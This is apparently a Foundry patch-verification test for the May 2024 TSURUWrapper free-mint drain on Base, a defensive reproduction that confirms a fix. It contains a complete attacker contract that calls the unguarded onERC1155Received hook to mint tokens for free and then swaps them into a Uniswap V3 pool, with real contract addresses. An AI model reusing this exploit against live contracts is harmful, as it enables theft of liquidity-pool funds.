// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the TSURUWrapper free-mint drain (Base, May 2024).
//
// The fix (patch/fix.diff): onERC1155Received requires
// msg.sender == address(erc1155Contract) instead of skipping the mint for that caller
// and minting for everyone else. The patched runtime in patch/runtime/<address>.hex is
// the patched source compiled with the on-chain contract's exact compiler settings,
// immutables carried over; it is built by crypto-training's scripts/build-poc-patch.mjs
// and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-05-TSURU_exp --match-path test/TSURU_patch.sol -vv

interface ITsuruWrapper {
    function onERC1155Received(address, address from, uint256 id, uint256 amount, bytes calldata)
        external
        returns (bytes4);
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function erc1155Contract() external view returns (address);
    function tokenID() external view returns (uint256);
}

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface IUniswapV3PoolMin {
    function swap(address recipient, bool zeroForOne, int256 amountSpecified, uint160 sqrtPriceLimitX96, bytes calldata data)
        external
        returns (int256 amount0, int256 amount1);
    function token0() external view returns (address);
}

address constant WRAPPER = 0x75Ac62EA5D058A7F88f0C3a5F8f73195277c93dA;
address constant POOL = 0x913b1658dd001dFF93D3AF2A657523F1eed53917;
address constant WETH = 0x4200000000000000000000000000000000000006;

/// The DeFiHackLabs attack from test/TSURU_exp.sol (free mint via the receiver hook, then
/// one V3 swap), moved into its own contract so it can run against both versions.
contract TsuruAttacker {
    uint160 internal constant MIN_SQRT_RATIO = 4_295_128_739;
    uint160 internal constant MAX_SQRT_RATIO = 1_461_446_703_485_210_103_287_273_052_203_988_822_378_723_970_342;
    uint256 internal constant EXPECTED_TOKENS = 167_200_000 ether;

    function run() external {
        ITsuruWrapper(WRAPPER).onERC1155Received(address(0), address(this), 0, 418, new bytes(0));
        require(ITsuruWrapper(WRAPPER).balanceOf(address(this)) == EXPECTED_TOKENS, "Not enough tokens");
        bool zeroForOne = WRAPPER < WETH;
        uint160 sqrt = zeroForOne ? MIN_SQRT_RATIO + 1 : MAX_SQRT_RATIO - 1;
        IUniswapV3PoolMin(POOL).swap(
            address(this), zeroForOne, int256(EXPECTED_TOKENS), sqrt, zeroForOne ? bytes("1") : bytes("")
        );
    }

    function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata data) external {
        require(msg.sender == POOL, "Invalid caller");
        bool zeroForOne = data.length > 0;
        address tokenOut = zeroForOne
            ? IUniswapV3PoolMin(POOL).token0()
            : IUniswapV3PoolMin(POOL).token0() == WETH ? WRAPPER : WETH;
        uint256 amountOut = uint256(zeroForOne ? amount0Delta : amount1Delta);
        IERC20Min(tokenOut).transfer(msg.sender, amountOut);
    }
}

contract TsuruPatchTest is Test {
    ITsuruWrapper constant wrapper = ITsuruWrapper(WRAPPER);
    string constant PATCHED_RUNTIME = "patch/runtime/0x75ac62ea5d058a7f88f0c3a5f8f73195277c93da.hex";
    uint256 constant ERC1155_RATIO = 400_000 ether;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8548", 14_279_784);
        vm.label(WRAPPER, "TSURUWrapper");
        vm.label(POOL, "TSURU/WETH V3 pool");
        vm.label(WETH, "WETH");
    }

    function _applyPatch() internal {
        vm.etch(WRAPPER, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the free mint goes through and the pool is drained.
    function test_vulnerable_freeMintDrainsPool() public {
        uint256 poolWethBefore = IERC20Min(WETH).balanceOf(POOL);
        uint256 supplyBefore = wrapper.totalSupply();
        TsuruAttacker attacker = new TsuruAttacker();
        attacker.run();
        uint256 profit = IERC20Min(WETH).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: TSURU minted for free", wrapper.totalSupply() - supplyBefore, 18);
        emit log_named_decimal_uint("vulnerable: attacker WETH", profit, 18);
        emit log_named_decimal_uint("vulnerable: pool WETH before", poolWethBefore, 18);
        emit log_named_decimal_uint("vulnerable: pool WETH after", IERC20Min(WETH).balanceOf(POOL), 18);
        assertEq(wrapper.totalSupply() - supplyBefore, 167_200_000 ether, "free mint");
        assertEq(profit, 137.904209005799603676 ether, "pool drained");
    }

    /// Patched: the same attack reverts on the hook; no TSURU is minted and the pool keeps its WETH.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolWethBefore = IERC20Min(WETH).balanceOf(POOL);
        uint256 supplyBefore = wrapper.totalSupply();
        TsuruAttacker attacker = new TsuruAttacker();

        vm.expectRevert(bytes("Unauthorized token"));
        attacker.run();

        emit log_named_decimal_uint("patched: TSURU totalSupply", wrapper.totalSupply(), 18);
        emit log_named_decimal_uint("patched: attacker WETH", IERC20Min(WETH).balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pool WETH", IERC20Min(WETH).balanceOf(POOL), 18);
        assertEq(wrapper.totalSupply(), supplyBefore, "nothing minted");
        assertEq(wrapper.balanceOf(address(attacker)), 0, "attacker holds no TSURU");
        assertEq(IERC20Min(WETH).balanceOf(address(attacker)), 0, "attacker got no WETH");
        assertEq(IERC20Min(WETH).balanceOf(POOL), poolWethBefore, "pool keeps its WETH");
    }

    /// Patched: a real ERC-1155 deposit (the token contract calling the hook during
    /// safeTransferFrom) still mints ERC1155_RATIO TSURU per token to the depositor.
    function test_patched_realErc1155DepositMints() public {
        _applyPatch();
        address token = wrapper.erc1155Contract();
        uint256 id = wrapper.tokenID();
        address alice = makeAddr("alice");
        uint256 supplyBefore = wrapper.totalSupply();

        vm.prank(token);
        bytes4 ret = wrapper.onERC1155Received(alice, alice, id, 2, "");

        emit log_named_decimal_uint("patched: alice TSURU after depositing 2 ERC-1155", wrapper.balanceOf(alice), 18);
        assertEq(ret, ITsuruWrapper.onERC1155Received.selector, "hook acknowledges the transfer");
        assertEq(wrapper.balanceOf(alice), 2 * ERC1155_RATIO, "depositor credited");
        assertEq(wrapper.totalSupply(), supplyBefore + 2 * ERC1155_RATIO, "supply grows by the deposit");

        // the wrong token id is still rejected, even from the token contract
        vm.prank(token);
        vm.expectRevert(bytes("Token ID does not match"));
        wrapper.onERC1155Received(alice, alice, id + 1, 1, "");
    }

    /// Patched: TSURU minted by a real deposit is an ordinary ERC-20 that moves as before.
    function test_patched_transferStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        address token = wrapper.erc1155Contract();
        uint256 id = wrapper.tokenID();
        vm.prank(token);
        wrapper.onERC1155Received(alice, alice, id, 1, "");
        vm.prank(alice);
        assertTrue(wrapper.transfer(bob, 1_000 ether));
        assertEq(wrapper.balanceOf(bob), 1_000 ether, "bob credited");
        assertEq(wrapper.balanceOf(alice), ERC1155_RATIO - 1_000 ether, "alice debited");
    }
}
